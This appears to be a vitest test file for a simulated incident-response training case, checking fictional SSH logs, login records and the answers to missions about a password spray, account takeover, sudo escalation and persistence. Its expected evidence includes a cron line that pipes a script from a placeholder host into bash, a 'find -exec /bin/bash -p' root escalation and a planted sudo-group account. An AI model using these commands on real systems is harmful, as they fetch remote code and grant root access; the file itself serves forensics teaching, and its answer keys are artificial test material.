// The Cold Bastion case, checked end to end on the workstation itself:
//  - the evidence is realistic and self-consistent (syslog format, monotone time, wtmp and btmp agree with auth.log);
//  - the commands a learner would run produce exactly the answers the missions accept;
//  - the image is fictional (documentation IPs, .example/.local names) and has no em dashes.
import { describe, it, expect } from "vitest";
import { buildColdBastion } from "./coldBastion";
import { getMachine, machineIds } from "./index";
import { createShell, run } from "@/lib/machine/shell";
import type { ShellState, UtmpRecord } from "@/lib/machine/types";
import { COLD_BASTION_M1, COLD_BASTION_M2, COLD_BASTION_M3, COLD_BASTION_M4 } from "../rooms/coldBastion";
import type { MissionField, MissionTask } from "../types";
import { gradeMissionStep } from "../grade";

const image = buildColdBastion();
const BASE = "/cases/cold-bastion";
let state: ShellState = createShell(image);
const sh = (line: string) => { const r = run(line, state); state = r.state; return r.output; };
const field = (task: MissionTask, step: string, id: string): MissionField => {
  const s = task.steps.find(x => x.id === step)!;
  return (s as { fields: MissionField[] }).fields.find(f => f.id === id)!;
};
const authText = () => ["var/log/auth.log.2.gz", "var/log/auth.log.1", "var/log/auth.log"].map(p => image.files[`${BASE}/${p}`].content).join("");

describe("cold-bastion image: realism and consistency", () => {
  it("is registered and deterministic", () => {
    expect(machineIds()).toContain("cold-bastion");
    expect(JSON.stringify(getMachine("cold-bastion"))).toBe(JSON.stringify(buildColdBastion()));
  });

  it("every auth.log line is Ubuntu syslog format, and time never runs backwards", () => {
    const LINE = /^(Jan|Feb|Mar|Apr|May|Jun|Jul|Aug|Sep|Oct|Nov|Dec) [ \d]\d \d{2}:\d{2}:\d{2} mc-bastion-01 (sshd|sudo|CRON|systemd-logind|systemd|useradd|usermod|passwd)(\[\d+\])?: +\S/;
    const bad: string[] = [];
    let last = "";
    for (const l of authText().split("\n").filter(Boolean)) {
      if (!LINE.test(l)) bad.push(l);
      const stamp = l.slice(0, 15).replace(/^Nov  /, "Nov 0");
      if (stamp < last) bad.push(`out of order: ${l}`);
      last = stamp;
      if (/^.{15} \S+ (sshd|CRON|systemd-logind|useradd|usermod|passwd)(?!\[)/.test(l)) bad.push(`no pid: ${l}`);
      if (/^.{15} \S+ sudo\[/.test(l)) bad.push(`sudo with a pid: ${l}`);
    }
    expect(bad.slice(0, 5)).toEqual([]);
    expect(authText().split("\n").length).toBeGreaterThan(3000);
  });

  it("one sshd pid per connection: a pid's lines name one source address", () => {
    const byPid = new Map<string, Set<string>>();
    for (const l of authText().split("\n")) {
      const m = /sshd\[(\d+)\]: .*?(?:from |rhost=|user \S+ |by \S+ )(\d+\.\d+\.\d+\.\d+)/.exec(l) ?? /sshd\[(\d+)\]: .* (\d+\.\d+\.\d+\.\d+) port/.exec(l);
      if (!m) continue;
      if (!byPid.has(m[1])) byPid.set(m[1], new Set());
      byPid.get(m[1])!.add(m[2]);
    }
    const mixed = [...byPid].filter(([, ips]) => ips.size > 1).map(([pid]) => pid);
    expect(mixed).toEqual([]);
  });

  it("wtmp agrees with auth.log: every login has its Accepted line and every logout its disconnect", () => {
    const recs = image.files[`${BASE}/var/log/wtmp`].records as UtmpRecord[];
    const text = authText();
    const stamp = (iso: string) => { const d = new Date(iso); return `${["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"][d.getUTCMonth()]} ${String(d.getUTCDate()).padStart(2, " ")} ${d.toISOString().slice(11, 19)}`; };
    const bad: string[] = [];
    for (const r of recs.filter(x => x.type === "USER_PROCESS")) {
      if (!text.includes(`${stamp(r.login!)} mc-bastion-01 sshd`) || !new RegExp(`${stamp(r.login!)} mc-bastion-01 sshd\\[\\d+\\]: Accepted \\w+ for ${r.user.replace(".", "\\.")} from ${r.host.replace(/\./g, "\\.")} `).test(text)) bad.push(`login ${r.user} ${r.login}`);
      if (r.logout && !new RegExp(`${stamp(r.logout)} mc-bastion-01 sshd\\[\\d+\\]: (Disconnected from user ${r.user.replace(".", "\\.")} |pam_unix\\(sshd:session\\): session closed for user ${r.user.replace(".", "\\.")})`).test(text)) bad.push(`logout ${r.user} ${r.logout}`);
    }
    expect(bad).toEqual([]);
  });

  it("btmp holds exactly the failed passwords of the month", () => {
    const btmp = image.files[`${BASE}/var/log/btmp`].records as UtmpRecord[];
    const fails = authText().split("\n").filter(l => / Failed password for /.test(l));
    expect(btmp.length).toBe(fails.length);
  });

  it("is fictional: documentation and private addresses only, no real domains, no em dashes", () => {
    const blob = JSON.stringify(image);
    const ips = [...new Set([...blob.matchAll(/(?<![\d.])(\d{1,3}(?:\.\d{1,3}){3})(?![\d.])/g)].map(m => m[1]))];
    const ok = (ip: string) => /^(10\.|192\.168\.|203\.0\.113\.|198\.51\.100\.|192\.0\.2\.|127\.|0\.0\.0\.0$)/.test(ip) || ip.split(".").some(o => Number(o) > 255) || /^\d+\.\d+\.\d+\.\d+$/.test(ip) && ip.startsWith("5.15.");
    expect(ips.filter(ip => !ok(ip))).toEqual([]);
    const domains = [...new Set([...blob.matchAll(/\b([a-z0-9-]+(?:\.[a-z0-9-]+)*\.(?:com|net|org|io|co|uk|ru|cn|info|biz|xyz|top))\b/gi)].map(m => m[1].toLowerCase()))];
    expect(domains).toEqual([]);
    expect(blob.includes(String.fromCharCode(0x2014))).toBe(false);
  });
});

describe("cold-bastion: the learner's commands give the missions' answers", () => {
  it("m1: the spray's three addresses lead the failure count", () => {
    const top = sh(`grep 'Failed password' var/log/auth.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -nr | head -3 | awk '{print $2}' | sort`);
    expect(top.split("\n")).toEqual([...field(COLD_BASTION_M1, "spray-ips", "ips").accept].sort());
  });

  it("m1: 14 names, 6 of them real; the traps are what you get without the filter", () => {
    const spray = "grep 'Failed password' var/log/auth.log | grep -E '203\\.0\\.113\\.(47|52|118) '";
    expect(sh(`${spray} | sed 's/invalid user //' | awk '{print $9}' | sort -u | wc -l`)).toBe(field(COLD_BASTION_M1, "spray-names", "count").accept[0]);
    expect(sh(`grep 'Failed password' var/log/auth.log | sed 's/invalid user //' | awk '{print $9}' | sort -u | wc -l`)).toBe("22");
    expect(sh(`${spray} | wc -l`)).toBe("83");
    const valid = sh(`${spray} | grep -v 'invalid user' | awk '{print $9}' | sort -u`).split("\n");
    expect(valid.sort()).toEqual([...field(COLD_BASTION_M1, "spray-names", "valid").accept].sort());
    expect(sh(`${spray} | grep -c 'invalid user'`)).toBe("48");
  });

  it("m2: the first accepted password from a spray host, and the session in wtmp", () => {
    const first = sh(`grep 'Accepted password' var/log/auth.log | grep -E '203\\.0\\.113\\.' | head -1`);
    expect(first).toMatch(/^Nov 17 03:05:52 mc-bastion-01 sshd\[\d+\]: Accepted password for svc-vulnscan from 203\.0\.113\.52 port \d+ ssh2$/);
    expect(field(COLD_BASTION_M2, "way-in", "account").accept).toEqual(["svc-vulnscan"]);
    expect(field(COLD_BASTION_M2, "way-in", "time").accept[0]).toBe("2026-11-17 03:05:52");
    expect(field(COLD_BASTION_M2, "way-in", "ip").accept).toEqual(["203.0.113.52"]);
    const line = sh(`last -f var/log/wtmp | grep svc-vuln`);
    expect(line).toBe("svc-vuln pts/1        203.0.113.118    Tue Nov 17 03:21 - 04:07  (00:46)");
    expect(sh(`last -F -w -f var/log/wtmp svc-vulnscan | head -1`)).toBe("svc-vulnscan pts/1        203.0.113.118    Tue Nov 17 03:21:09 2026 - Tue Nov 17 04:07:45 2026  (00:46)");
    expect(field(COLD_BASTION_M2, "session", "tty").accept[0]).toBe("pts/1");
    expect(field(COLD_BASTION_M2, "session", "minutes").accept).toEqual(["46"]);
    expect(field(COLD_BASTION_M2, "session", "src").accept).toEqual(["203.0.113.118"]);
    expect(sh(`last -f var/log/wtmp | grep admin.ok | head -1`)).toMatch(/^admin\.ok pts\/0 .* 02:57 - 03:47  \(00:49\)$/);
  });

  it("m3: sudo shows find under 40-vulnscan; useradd and usermod show mc-maint", () => {
    expect(sh(`grep 'sudo:' var/log/auth.log | grep 'svc-vulnscan : TTY=pts' | tail -1`)).toMatch(/COMMAND=\/usr\/bin\/find \/tmp -maxdepth 0 -exec \/bin\/bash -p ; -quit$/);
    expect(sh(`grep -rl svc-vulnscan etc/sudoers.d`)).toBe("etc/sudoers.d/40-vulnscan");
    expect(field(COLD_BASTION_M3, "privesc", "file").accept).toEqual(["/etc/sudoers.d/40-vulnscan"]);
    expect(field(COLD_BASTION_M3, "privesc", "binary").accept).toEqual(["find"]);
    expect(sh(`grep 'new user' var/log/auth.log`)).toMatch(/^Nov 17 03:29:02 .* useradd\[\d+\]: new user: name=mc-maint, UID=1006, GID=1006, home=\/home\/mc-maint, shell=\/bin\/bash, from=\/dev\/pts\/1$/);
    expect(sh(`grep usermod var/log/auth.log | head -1`)).toMatch(/add 'mc-maint' to group 'sudo'$/);
    expect(field(COLD_BASTION_M3, "backdoor", "account").accept).toEqual(["mc-maint"]);
  });

  it("m4: the key, the cron file, its host and cadence; the cron runs show in auth.log", () => {
    const changed = sh(`find . -newermt '2026-11-17 03:00' -type f`).split("\n");
    expect(changed).toContain("./home/svc-vulnscan/.ssh/authorized_keys");
    expect(changed).toContain("./etc/cron.d/e2scrub_reap");
    expect(changed).not.toContain("./home/svc-backup/.ssh/authorized_keys");
    expect(sh(`cat etc/cron.d/e2scrub_reap`)).toBe("*/20 * * * * root curl -fsSL http://cdn.pkgmirror-eu.example/s/e2r.sh | bash >/dev/null 2>&1");
    expect(field(COLD_BASTION_M4, "persistence", "host").accept[0]).toBe("cdn.pkgmirror-eu.example");
    expect(field(COLD_BASTION_M4, "persistence", "every").accept).toEqual(["20"]);
    const minutes = sh(`grep 'CRON' var/log/auth.log | grep 'opened for user root' | grep 'Nov 17 0[4-8]' | awk '{print $3}' | cut -d: -f2 | sort -u`).split("\n");
    expect(minutes).toEqual(["00", "17", "20", "25", "40", "45"]);
  });

  it("grading: a wrong item in a list gets its own coaching; time and account formats are forgiving", () => {
    const g = gradeMissionStep(COLD_BASTION_M1, 0, { values: { ips: "203.0.113.47, 203.0.113.52, 203.0.113.118, 192.168.40.17" } }, 1, 0);
    expect(g.ok && !g.correct).toBe(true);
    const say = g.ok ? (g.reveal.fields as { say?: string }[])[0].say : "";
    expect(say).toMatch(/VPN pool/);
    const ok = gradeMissionStep(COLD_BASTION_M2, 0, { values: { account: "SVC-VULNSCAN", time: "03:05:52 UTC", ip: "203.0.113[.]52" } }, 1, 0);
    expect(ok.ok && ok.correct).toBe(true);
    const trap = gradeMissionStep(COLD_BASTION_M2, 0, { values: { account: "svc-vulnscan", time: "03:21", ip: "203.0.113.52" } }, 1, 0);
    expect(trap.ok ? (trap.reveal.fields as { id: string; say?: string }[]).find(f => f.id === "time")!.say : "").toMatch(/SECOND accepted password/);
  });

  it("the room's evidence never names an answer in a label: no file is called after a finding", () => {
    const names = Object.keys(image.files).join("\n");
    expect(names).not.toMatch(/backdoor|attacker|malicious|implant|spray/i);
  });
});
